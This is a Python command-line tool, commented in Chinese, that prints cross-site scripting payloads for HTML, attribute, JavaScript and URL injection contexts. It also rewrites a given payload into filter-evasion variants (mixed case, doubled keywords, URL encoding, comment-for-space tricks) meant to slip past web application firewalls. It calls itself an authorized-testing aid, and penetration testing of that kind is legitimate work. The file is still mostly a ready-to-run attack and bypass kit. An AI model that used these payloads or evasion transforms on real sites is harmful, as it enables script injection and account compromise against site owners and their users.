#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""XSS payload 生成器（配套 web/xss-*.md）

功能：
  gen      按注入上下文（HTML/属性/JS/URL）生成 payload
  bypass   对基础 payload 做 WAF 过滤绕过变形（大小写/双写/编码/事件）

用法：
  python xss_payload_kit.py gen -c js
  python xss_payload_kit.py bypass -p "<script>alert(1)</script>"

仅用于授权测试。纯标准库。
"""
import argparse

PAYLOADS = {
    "html": [
        "<script>alert(document.domain)</script>",
        "<img src=x onerror=alert(document.domain)>",
        "<svg/onload=alert(document.domain)>",
        "<details open ontoggle=alert(document.domain)>",
    ],
    "attr": [
        "\" onmouseover=alert(1) x=\"",
        "' onfocus=alert(1) autofocus='",
        "\" autofocus onfocus=alert(1) //",
    ],
    "js": [
        "';alert(1);//",
        "\"-alert(1)-\"",
        "</script><script>alert(1)</script>",
        "{{constructor.constructor('alert(1)')()}}",
    ],
    "url": [
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "JaVaScRiPt:alert(1)",
    ],
}


def cmd_gen(args):
    kinds = [args.context] if args.context else list(PAYLOADS)
    for k in kinds:
        print(f"\n== 上下文: {k} ==")
        for p in PAYLOADS[k]:
            print(f"  {p}")
    print("\n[!] 用法提醒：先判断注入点在哪个上下文（标签内/属性内/JS 变量内/URL），")
    print("    上下文不对，再花哨的 payload 也打不进去。")


def cmd_bypass(args):
    p = args.payload
    variants = {
        "大小写混合": "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(p)),
        "标签内双写": p.replace("script", "scrscriptipt"),
        "实体绕过":   p.replace("<", "&lt;").replace(">", "&gt;"),  # 展示被过滤后的样子
        "引号实体":   p.replace('"', "&quot;").replace("'", "&#39;"),
        "URL 编码":   "".join(f"%{ord(c):02X}" if c in "<>\"'/" else c for c in p),
        "去空格":     p.replace(" ", "/**/"),
        "换行混淆":   p.replace(">", ">\n"),
    }
    print(f"[*] 基础 payload: {p}\n")
    for name, v in variants.items():
        print(f"== {name}\n   {v}\n")
    print("[!] 绕过思路：过滤器删什么就'喂'什么（双写）、黑名单大小写不敏感就换大小写、")
    print("    空格被删就用 /**/ 或 %0a 代替、关键字被拦就用事件/编码拆开。")


def main():
    ap = argparse.ArgumentParser(description="XSS payload 生成器（仅授权测试）")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("gen", help="按上下文生成 payload")
    p.add_argument("-c", "--context", choices=list(PAYLOADS))
    p.set_defaults(func=cmd_gen)

    p = sub.add_parser("bypass", help="过滤绕过变形")
    p.add_argument("-p", "--payload", required=True)
    p.set_defaults(func=cmd_bypass)

    args = ap.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
